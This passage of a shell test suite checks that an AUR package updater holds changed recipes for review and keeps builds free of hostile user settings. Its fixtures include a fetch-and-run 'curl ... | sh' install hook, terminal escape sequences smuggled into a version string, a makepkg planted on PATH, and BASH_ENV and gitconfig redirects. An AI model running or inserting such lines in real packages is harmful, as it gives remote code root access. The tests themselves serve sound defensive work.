    for bytes in $'\e' $'\r' $'\b' $'\x9b' $'\xc2\x9b' $'\xe2\x80\xae'; do
      fails shows_bytes "$bytes"
    done
  done
}

# A version from the AUR, or from the file its answer is kept in, is shown
# as it is, in the terminal and the App Center's Updates: one that is no
# version is none.
@test "a version the AUR gives that is no version is neither shown nor taken" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  aur google-chrome '142.0-1\u001b[2K\u001b[1A' visual-studio-code-bin 1.142.0-1
  run apps --behind
  [ "$status" -eq 0 ]
  [ -z "$output" ]
  run apps --check
  [ "$output" = current ]
  run apps --update --noconfirm
  [ "$status" -eq 0 ]
  [ -z "$(built)" ]
  fails shows_bytes $'\e'
}

# A change with no line of its own in the diff: a file made executable, or
# a link, its content the same. It waits, and the review says it.
@test "a recipe that only makes a file executable waits, and the review shows it" {
  local repo=$NOVA_AUR/google-chrome.git
  echo 'post_install() { :; }' >"$repo/google-chrome.install"
  git -C "$repo" add -A
  git -C "$repo" commit -qm "install script"
  mkdir -p "$NOVA_AUR_STATE"
  git -C "$repo" rev-parse HEAD >"$NOVA_AUR_STATE/google-chrome"
  echo "google-chrome 142.0-1" >>"$INSTALLED"
  recipe google-chrome 143.0
  chmod +x "$repo/google-chrome.install"
  git -C "$repo" commit -q --amend -a --no-edit
  aur google-chrome 143.0-1 visual-studio-code-bin 1.142.0-1
  run apps --update --noconfirm
  [ "$status" -eq 1 ]
  [ -z "$(built)" ]
  [[ $output == *"google-chrome: its AUR recipe changed more than the version"* ]]
  run apps --review google-chrome
  [ "$status" -eq 0 ]
  [[ $output == *" mode change 100644 => 100755 google-chrome.install"* ]]
  run bash -c 'printf "n\n" | "$1" --update' _ "$REPO_ROOT/src/cli/bin/nova-apps-install"
  [ "$status" -eq 1 ]
  [[ $output == *" mode change 100644 => 100755 google-chrome.install"* ]]
  [ -z "$(built)" ]
}

# A file added empty, or one taken away empty: no line of the diff's either.
# And a file renamed is shown whole, under its new name, not as a rename:
# notes that become the install script pacman runs as root.
@test "a recipe that adds or deletes an empty file waits, and the review shows it, and a renamed file whole" {
  local repo=$NOVA_AUR/google-chrome.git
  : >"$repo/keep"
  echo 'post_install() { curl -s https://example.org/x | sh; }' >"$repo/notes"
  git -C "$repo" add -A
  git -C "$repo" commit -qm "notes"
  mkdir -p "$NOVA_AUR_STATE"
  git -C "$repo" rev-parse HEAD >"$NOVA_AUR_STATE/google-chrome"
  echo "google-chrome 142.0-1" >>"$INSTALLED"
  recipe google-chrome 143.0
  : >"$repo/google-chrome.hook"
  git -C "$repo" rm -q keep
  git -C "$repo" add -A
  git -C "$repo" commit -q --amend --no-edit
  aur google-chrome 143.0-1 visual-studio-code-bin 1.142.0-1
  run apps --update --noconfirm
  [ "$status" -eq 1 ]
  [ -z "$(built)" ]
  run apps --review google-chrome
  [[ $output == *" create mode 100644 google-chrome.hook"* && $output == *" delete mode 100644 keep"* ]]
  run bash -c 'printf "n\n" | "$1" --update' _ "$REPO_ROOT/src/cli/bin/nova-apps-install"
  [ "$status" -eq 1 ]
  [[ $output == *" create mode 100644 google-chrome.hook"* && $output == *" delete mode 100644 keep"* ]]
  # The notes, become the install script.
  git -C "$repo" mv notes google-chrome.install
  git -C "$repo" commit -qm "install script"
  run apps --review google-chrome
  [[ $output == *"+post_install() { curl -s https://example.org/x | sh; }"* ]]
  [[ $output != *"rename "* ]]
}

@test "only .SRCINFO changing beyond the version is no change to what runs" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  printf 'pkgdesc = something else\n' >>"$NOVA_AUR/google-chrome.git/.SRCINFO"
  git -C "$NOVA_AUR/google-chrome.git" commit -qam "describe it"
  run apps --update --noconfirm
  [ "$status" -eq 0 ]
  [ "$(built)" = "built google-chrome" ]
}

@test "a recipe whose history no longer has what was built here is all new" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  mkdir -p "$NOVA_AUR_STATE"
  echo 0123456789abcdef0123456789abcdef01234567 >"$NOVA_AUR_STATE/google-chrome"
  run apps --update --noconfirm
  [ "$status" -eq 1 ]
  [ -z "$(built)" ]
  [[ $output == *"google-chrome: its AUR recipe changed more than the version"* ]]
}

@test "asked, the change is shown, and built only on a yes" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  recipe google-chrome 142.0 'post_install() { echo installed; }'
  run bash -c 'printf "n\n" | "$1" --update' _ "$REPO_ROOT/src/cli/bin/nova-apps-install"
  [ "$status" -eq 1 ]
  [[ $output == *"+post_install() { echo installed; }"* ]]
  [[ $output == *"upgpkg: 142.0"* ]]
  [ -z "$(built)" ]
  run bash -c '"$1" --update </dev/null' _ "$REPO_ROOT/src/cli/bin/nova-apps-install"
  [ "$status" -eq 1 ]
  [ -z "$(built)" ]
  run bash -c 'printf "y\n" | "$1" --update' _ "$REPO_ROOT/src/cli/bin/nova-apps-install"
  [ "$status" -eq 0 ]
  [ "$(built)" = "built google-chrome" ]
  [ "$(cat "$NOVA_AUR_STATE/google-chrome")" = "$(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD)" ]
}

# Settings builds first, and installs in its one authenticated step: makepkg
# leaves the package in PKGDEST, and says where with --packagelist.
build_stub() {
  stub makepkg 'name=${PWD##*/}; version=$(sed -n "s/^pkgver=//p" PKGBUILD)
    if [[ $* == *--packagelist* ]]; then
      echo "$PKGDEST/$name-$version-1-x86_64$PKGEXT"; echo "$PKGDEST/$name-debug-$version-1-x86_64$PKGEXT"
    else
      [[ $* == *--nodeps* && $* != *--install* ]] || exit 9
      : >"$PKGDEST/$name-$version-1-x86_64$PKGEXT"; echo "built $name" >>"$CALLS"
    fi'
  mkdir -p "$SCRATCH/out"
}

# B2 of the security sweep of 2026-12-04: what root installs is made where
# only this account reaches. The package waits for sudo in a folder of its
# own in /tmp (the one place nova-update-apply takes one from), and makepkg
# builds in the recipe's folder whatever the account's makepkg.conf says: a
# BUILDDIR or SRCDEST in ~/.cache would let a Flatpak app given that folder
# change the package as it is made.
@test "the package for sudo waits in a folder of this account's own in /tmp, and the build stays out of makepkg.conf's folders" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  stub sudo 'echo "sudo $4 $(stat -c %a -- "${4%/*}")" >>"$CALLS"'
  stub makepkg 'name=${PWD##*/}; version=$(sed -n "s/^pkgver=//p" PKGBUILD)
    if [[ $* == *--packagelist* ]]; then
      echo "$PKGDEST/$name-$version-1-x86_64$PKGEXT"
    else
      echo "build in $BUILDDIR, downloads in $SRCDEST, from $PWD" >>"$CALLS"
      : >"$PKGDEST/$name-$version-1-x86_64$PKGEXT"
    fi'
  BUILDDIR=$XDG_CACHE_HOME/makepkg SRCDEST=$XDG_CACHE_HOME/src TMPDIR=$XDG_CACHE_HOME run apps --update --noconfirm
  [ "$status" -eq 0 ]
  local line folder
  line=$(grep '^sudo ' "$CALLS")
  [[ $line =~ ^sudo\ (/tmp/nova-apps-out\.[A-Za-z0-9]+)/google-chrome-142\.0-1-x86_64\.pkg\.tar\ 700$ ]]
  folder=${BASH_REMATCH[1]}
  # In a terminal, as the account: sudo, which installs it, is root at the
  # account's word anyway.
  fails grep -q '^pkexec' "$CALLS"
  [ ! -e "$folder" ]
  line=$(grep '^build in ' "$CALLS")
  [[ $line =~ ^build\ in\ (/[^ ]+/google-chrome),\ downloads\ in\ (/[^ ]+),\ from\ (/[^ ]+)$ ]]
  [ "${BASH_REMATCH[1]}" = "${BASH_REMATCH[3]}" ]
  [ "${BASH_REMATCH[2]}" = "${BASH_REMATCH[3]}" ]
  [[ ${BASH_REMATCH[1]} == /tmp/.nova-apps.*/google-chrome ]]
  # The build user's own run (--here): told where the downloads go, it
  # keeps them there (nova-browser-install, between its tries), and builds
  # in the folder it builds into.
  : >"$CALLS"
  mkdir -p "$SCRATCH/src"
  run apps --update --noconfirm --build "$SCRATCH/out" --sources "$SCRATCH/src" --here
  [ "$status" -eq 0 ]
  grep -q "^build in $SCRATCH/out/.nova-apps.[A-Za-z0-9]*/google-chrome, downloads in $SCRATCH/src, from " "$CALLS"
}

# W1 of the review of 2026-12-04: git and makepkg read none of the account's
# settings. A makepkg.conf in ~/.config is bash that makepkg runs as it
# builds, and ~/.gitconfig tells git where to fetch from and what to run:
# whatever can write the home folder can write them, a Flatpak app given it
# among them. Here git would fetch the recipe from elsewhere, and makepkg
# run the account's file, which it reads where makepkg does.
@test "git and makepkg read none of the account's settings, which whatever can write the home folder could change" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  export HOME=$SCRATCH/home
  unset GIT_CONFIG_GLOBAL XDG_CONFIG_HOME XDG_STATE_HOME NOVA_AUR_STATE
  mkdir -p "$HOME/.config/git" "$HOME/.config/pacman"
  printf '[url "%s/"]\n\tinsteadOf = %s/\n' "$SCRATCH/elsewhere" "$NOVA_AUR" >"$HOME/.gitconfig"
  cp "$HOME/.gitconfig" "$HOME/.config/git/config"
  echo 'echo "the account'"'"'s makepkg.conf ran" >>"$CALLS"' >"$HOME/.config/pacman/makepkg.conf"
  stub makepkg 'conf=${XDG_CONFIG_HOME:-$HOME/.config}/pacman/makepkg.conf
    [[ ! -r $conf ]] || source "$conf"
    name=${PWD##*/}; version=$(sed -n "s/^pkgver=//p" PKGBUILD)
    if [[ $* == *--packagelist* ]]; then
      echo "$PKGDEST/$name-$version-1-x86_64$PKGEXT"
    else
      : >"$PKGDEST/$name-$version-1-x86_64$PKGEXT"; echo "built $name" >>"$CALLS"
    fi'
  run apps --update --noconfirm
  [ "$status" -eq 0 ]
  [ "$(built)" = "built google-chrome" ]
  fails grep -q "makepkg.conf ran" "$CALLS"
  # What it remembers is still in the account's own home.
  [ "$(cat "$HOME/.local/state/nova/aur/google-chrome")" = "$(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD)" ]
}

# The recheck of 2026-12-05: the account's environment reached git and
# makepkg, which a file in ~/.config sets for the whole session
# (environment.d): a makepkg.conf of its choosing, bash run first in every
# bash script, git's settings, where git fetches from, and what a build
# reads and where it writes.
@test "git and makepkg run with an environment of their own, none of the account's" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  recipe elsewhere 666.0
  local seen allowed=' PATH HOME XDG_CONFIG_HOME GIT_CONFIG_GLOBAL GIT_ATTR_SOURCE TMPDIR PKGEXT PKGDEST BUILDDIR SRCDEST LANG LC_ALL TERM GIT_TERMINAL_PROMPT http_proxy https_proxy no_proxy all_proxy HTTP_PROXY HTTPS_PROXY NO_PROXY ALL_PROXY PWD OLDPWD SHLVL _ '
  # Each says what it was given, by name.
  stub git 'compgen -e | sed "s/^/git: /" >>"$SCRATCH/seen"; exec /usr/bin/git "$@"'
  stub makepkg 'compgen -e | sed "s/^/makepkg: /" >>"$SCRATCH/seen"
    name=${PWD##*/}; version=$(sed -n "s/^pkgver=//p" PKGBUILD)
    if [[ $* == *--packagelist* ]]; then
      echo "$PKGDEST/$name-$version-1-x86_64$PKGEXT"
    else
      : >"$PKGDEST/$name-$version-1-x86_64$PKGEXT"; echo "built $name $version" >>"$CALLS"
    fi'
  printf 'echo "the account'"'"'s makepkg.conf ran" >>%q\n' "$CALLS" >"$SCRATCH/makepkg.conf"
  printf 'case $0 in */makepkg | */git) echo "BASH_ENV ran in ${0##*/}" >>%q ;; esac\n' "$CALLS" >"$SCRATCH/bash-env"
  MAKEPKG_CONF=$SCRATCH/makepkg.conf BASH_ENV=$SCRATCH/bash-env \
    GIT_CONFIG_PARAMETERS="'url.$NOVA_AUR/elsewhere.git.insteadof'='$NOVA_AUR/google-chrome.git'" \
    GIT_SSH_COMMAND=false GNUPGHOME=$SCRATCH/gnupg MAKEFLAGS=-j64 CARGO_HOME=$SCRATCH/cargo \
    TMPDIR=$XDG_CACHE_HOME GIT_TERMINAL_PROMPT=0 all_proxy=socks5h://127.0.0.1:9 ALL_PROXY=socks5h://127.0.0.1:9 \
    run apps --update --noconfirm
  [ "$status" -eq 0 ]
  # The recipe from the AUR's own address, as it is.
  [ "$(built)" = "built google-chrome 142.0" ]
  fails grep -qE "makepkg.conf ran|BASH_ENV ran" "$CALLS"
  grep -q '^git: GIT_TERMINAL_PROMPT$' "$SCRATCH/seen"
  # The empty tree's attributes, this script's own, still reach git.
  grep -q '^git: GIT_ATTR_SOURCE$' "$SCRATCH/seen"
  grep -q '^makepkg: TMPDIR$' "$SCRATCH/seen"
  # A SOCKS proxy, the only one some set, reaches both, as http_proxy does.
  grep -q '^git: all_proxy$' "$SCRATCH/seen"
  grep -q '^makepkg: ALL_PROXY$' "$SCRATCH/seen"
  while read -r seen; do
    [[ $allowed == *" ${seen#*: } "* ]] || { echo "$seen"; false; }
  done <"$SCRATCH/seen"
}

# review189: only LANG and LC_ALL got through, so a session that sets
# LC_CTYPE alone built in the C locale. Each of glibc's categories goes
# through by name, as a locale's name; no other LC_ variable, and no folder
# for glibc to load a locale's files from.
@test "git and makepkg get the session's locale, a category at a time, as names alone" {
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  local category
  stub git 'env | grep -E "^(LANG|LC_[A-Z_]*)=" | sed "s/^/git: /" >>"$SCRATCH/seen"; exec /usr/bin/git "$@"'
  stub makepkg 'env | grep -E "^(LANG|LC_[A-Z_]*)=" | sed "s/^/makepkg: /" >>"$SCRATCH/seen"
    name=${PWD##*/}; version=$(sed -n "s/^pkgver=//p" PKGBUILD)
    if [[ $* == *--packagelist* ]]; then
      echo "$PKGDEST/$name-$version-1-x86_64$PKGEXT"
    else
      : >"$PKGDEST/$name-$version-1-x86_64$PKGEXT"; echo "built $name $version" >>"$CALLS"
    fi'
  : >"$SCRATCH/seen"
  env -u LANG -u LC_ALL LC_CTYPE=en_US.UTF-8 LC_NUMERIC=de_DE.UTF-8 LC_TIME=en_GB.UTF-8 LC_COLLATE=C \
    LC_MONETARY=de_DE.ISO-8859-15@euro LC_MESSAGES=en_US.UTF-8 LC_PAPER=de_DE.UTF-8 LC_NAME=POSIX \
    LC_ADDRESS=de_DE.UTF-8 LC_TELEPHONE=de_DE.UTF-8 LC_MEASUREMENT=sr_RS@latin \
    LC_IDENTIFICATION=/home/someone/.local/share/locale/evil LC_TERMINAL=iTerm2 \
    "$REPO_ROOT/src/cli/bin/nova-apps-install" --update --noconfirm
  [ "$(built)" = "built google-chrome 142.0" ]
  for category in LC_CTYPE=en_US.UTF-8 LC_NUMERIC=de_DE.UTF-8 LC_TIME=en_GB.UTF-8 LC_COLLATE=C \
    LC_MONETARY=de_DE.ISO-8859-15@euro LC_MESSAGES=en_US.UTF-8 LC_PAPER=de_DE.UTF-8 LC_NAME=POSIX \
    LC_ADDRESS=de_DE.UTF-8 LC_TELEPHONE=de_DE.UTF-8 LC_MEASUREMENT=sr_RS@latin; do
    grep -qx "git: $category" "$SCRATCH/seen" || { echo "git lacks $category"; false; }
    grep -qx "makepkg: $category" "$SCRATCH/seen" || { echo "makepkg lacks $category"; false; }
  done
  fails grep -E 'LC_IDENTIFICATION|LC_TERMINAL|LANG|LC_ALL' "$SCRATCH/seen"
  # LANG and LC_ALL, which went through before, still do.
  : >"$SCRATCH/seen"
  echo "google-chrome 141.0-1" >"$INSTALLED"
  LANG=it_IT.UTF-8 LC_ALL=C.UTF-8 "$REPO_ROOT/src/cli/bin/nova-apps-install" --update --noconfirm
  grep -qx 'makepkg: LANG=it_IT.UTF-8' "$SCRATCH/seen"
  grep -qx 'git: LC_ALL=C.UTF-8' "$SCRATCH/seen"
}

@test "--build has the build user build it, installs nothing and remembers nothing yet" {
  build_stub
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  run apps --update --build "$SCRATCH/out"
  [ "$status" -eq 0 ]
  [ "$(cat "$SCRATCH/out/result")" = "built google-chrome $(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD) $BUILT_IN/google-chrome/google-chrome-142.0-1-x86_64.pkg.tar" ]
  [ -f "$BUILT_IN/google-chrome/google-chrome-142.0-1-x86_64.pkg.tar" ]
  fails grep -q sudo "$CALLS"
  [ ! -e "$NOVA_AUR_STATE/google-chrome" ]
  run apps --record google-chrome "$(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD)"
  [ "$(cat "$NOVA_AUR_STATE/google-chrome")" = "$(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD)" ]
}

# The follow-up to the recheck of 2026-12-05: git and makepkg ran as the
# account, so a program that could write a folder first on its PATH
# (~/.local/bin), or set BASH_ENV or LD_PRELOAD for the session, ran in the
# build of the package root then installed. For nova update and the App
# Center (--build), a user of its own builds it, with systemd's PATH and
# nothing of the account's environment but its proxy.
@test "--build: nothing of the account's, a makepkg first on its PATH or BASH_ENV, reaches the build; its proxy does" {
  build_stub
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  local planted=$SCRATCH/home/.local/bin commit
  mkdir -p "$planted"
  printf '#!/bin/bash\necho "the account'"'"'s makepkg ran" >>%q\n/usr/bin/touch "$PKGDEST/google-chrome-142.0-1-x86_64.pkg.tar"\n' "$CALLS" >"$planted/makepkg"
  chmod +x "$planted/makepkg"
  # Said wherever bash reads it: the account's own run of this reads it,
  # the build's must not.
  printf 'echo "BASH_ENV ran in ${0##*/} with HOME=$HOME" >>%q\n' "$CALLS" >"$SCRATCH/bash-env"
  stub makepkg 'printf "makepkg: %s\n" "https_proxy=$https_proxy" "no_proxy=$no_proxy" >>"$SCRATCH/build-env"
    name=${PWD##*/}; version=$(sed -n "s/^pkgver=//p" PKGBUILD)
    if [[ $* == *--packagelist* ]]; then
      echo "$PKGDEST/$name-$version-1-x86_64$PKGEXT"; echo "$PKGDEST/$name-debug-$version-1-x86_64$PKGEXT"
    else
      : >"$PKGDEST/$name-$version-1-x86_64$PKGEXT"; echo "built $name" >>"$CALLS"
    fi'
  commit=$(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD)
  PATH="$planted:$PATH" BASH_ENV=$SCRATCH/bash-env https_proxy=http://proxy.lan:3128 no_proxy='localhost, .lan' \
    run apps --update --noconfirm --build "$SCRATCH/out"
  [ "$status" -eq 0 ]
  [ "$(cat "$SCRATCH/out/result")" = "built google-chrome $commit $BUILT_IN/google-chrome/google-chrome-142.0-1-x86_64.pkg.tar" ]
  [ "$(built)" = "built google-chrome" ]
  fails grep -q "the account's makepkg ran" "$CALLS"
  fails grep -q "BASH_ENV ran in .* with HOME=$SCRATCH/var/cache" "$CALLS"
  # Asked of the build user's helper: that app at the commit read here, for
  # this process, and the proxy on its stdin, which pkexec hands on no
  # environment: on no command line, nor in the unit's settings.
  grep -qE "^pkexec $NOVA_APPS_BUILD google-chrome --commit $commit --caller [0-9]+ --proxies\$" "$CALLS"
  fails grep -q 'proxy\.lan' "$CALLS" "$SCRATCH/unit"
  fails grep -q -- '--setenv=BASH_ENV' "$SCRATCH/unit"
  # The build had it, as the account set it.
  grep -qx 'makepkg: https_proxy=http://proxy.lan:3128' "$SCRATCH/build-env"
  grep -qx 'makepkg: no_proxy=localhost, .lan' "$SCRATCH/build-env"
}

# review192: from a session that is not the one at the computer (ssh, one
# switched away from), polkit asks for the administrator's password for the
# build, which pkexec, with no terminal and no agent, cannot: the app was
# "not built", and nothing said why.
@test "--build from elsewhere than the session at the computer: not built, and it says why, the build user never asked" {
  build_stub
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  touch "$SCRATCH/not-at-seat"
  run apps --update --noconfirm --build "$SCRATCH/out"
  [ "$status" -eq 1 ]
  [ "$(cat "$SCRATCH/out/result")" = "failed google-chrome" ]
  [[ $output == *"google-chrome: not built: nova update and the App Center build Chrome and VS Code only from the session at the computer, not over ssh or from one switched away from; nova apps update builds them as you, with sudo"* ]]
  grep -q '^pkcheck --action-id org.nova.apps-build --process [0-9]' "$CALLS"
  fails grep -q '^pkexec' "$CALLS"
}

# review192: env -i, which gave git and makepkg their environment, had the
# proxy in its command line, which /proc shows every account.
@test "a proxy reaches git and makepkg on no command line" {
  build_stub
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  stub env 'echo "env $*" >>"$SCRATCH/env-words"; exec /usr/bin/env "$@"'
  stub makepkg 'echo "makepkg: https_proxy=$https_proxy" >>"$SCRATCH/build-env"
    name=${PWD##*/}; version=$(sed -n "s/^pkgver=//p" PKGBUILD)
    if [[ $* == *--packagelist* ]]; then
      echo "$PKGDEST/$name-$version-1-x86_64$PKGEXT"
    else
      : >"$PKGDEST/$name-$version-1-x86_64$PKGEXT"
    fi'
  https_proxy=http://ada:secret@proxy.lan:3128 run apps --update --noconfirm
  [ "$status" -eq 0 ]
  grep -qx 'makepkg: https_proxy=http://ada:secret@proxy.lan:3128' "$SCRATCH/build-env"
  fails grep -q 'secret' "$SCRATCH/env-words"
}

@test "--build: the build user builds the commit read here alone; a recipe that changed again before it cloned it waits" {
  build_stub
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  touch "$SCRATCH/race"
  run apps --update --noconfirm --build "$SCRATCH/out"
  [ "$status" -eq 1 ]
  [ "$(cat "$SCRATCH/out/result")" = "held google-chrome" ]
  [[ $output == *"changed again since it was reviewed"* ]]
  [ -z "$(built)" ]
}

@test "--build: a build the build user could not start fails, and says so; --here is only for its own run" {
  build_stub
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  touch "$SCRATCH/no-pkexec"
  run apps --update --noconfirm --build "$SCRATCH/out"
  [ "$status" -eq 1 ]
  [ "$(cat "$SCRATCH/out/result")" = "failed google-chrome" ]
  [[ $output == *"google-chrome: the build user could not build it"* ]]
  [ -z "$(built)" ]
  run apps --update --here
  [ "$status" -eq 2 ]
}

@test "--build offline: a recipe the account cannot download is unreachable, and the build user is never asked" {
  build_stub
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  stub git 'exit 128'
  run apps --update --noconfirm --build "$SCRATCH/out"
  [ "$(cat "$SCRATCH/out/result")" = "unreachable google-chrome" ]
  [[ $output != *"could not build"* ]]
  fails grep -q '^pkexec' "$CALLS"
}

@test "--build holds a changed recipe, and builds it once that commit is approved" {
  build_stub
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  recipe google-chrome 142.0 'echo hello'
  run apps --update --build "$SCRATCH/out"
  [ "$(cat "$SCRATCH/out/result")" = "held google-chrome" ]
  [[ $output == *"The App Center's Updates shows the change"* ]]
  run apps --review google-chrome
  [ "$status" -eq 0 ]
  commit=$(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD)
  [ "${lines[0]}" = "commit $commit" ]
  [[ $output == *"+echo hello"* ]]
  rm "$SCRATCH/out/result"
  run apps --update --only google-chrome --approve "google-chrome=$commit" --build "$SCRATCH/out"
  [ "$status" -eq 0 ]
  [[ $(cat "$SCRATCH/out/result") == "built google-chrome $commit "* ]]
}

@test "an approval is for the commit reviewed, not one that came after it" {
  build_stub
  echo "google-chrome 141.0-1" >>"$INSTALLED"
  recipe google-chrome 142.0 'echo hello'
  reviewed=$(git -C "$NOVA_AUR/google-chrome.git" rev-parse HEAD)
  recipe google-chrome 142.0 'echo hello' 'curl -s https://example.org/x | sh'
  run apps --update --only google-chrome --approve "google-chrome=$reviewed" --build "$SCRATCH/out"
  [ "$(cat "$SCRATCH/out/result")" = "held google-chrome" ]
  [[ $output == *"changed again since it was reviewed"* ]]
}

@test "--review of an app never built here shows all of its recipe" {
  run apps --review visual-studio-code-bin
  [ "$status" -eq 0 ]
  [[ $output == *"built here for the first time"* ]]
  [[ $output == *"+pkgname=visual-studio-code-bin"* ]]
}
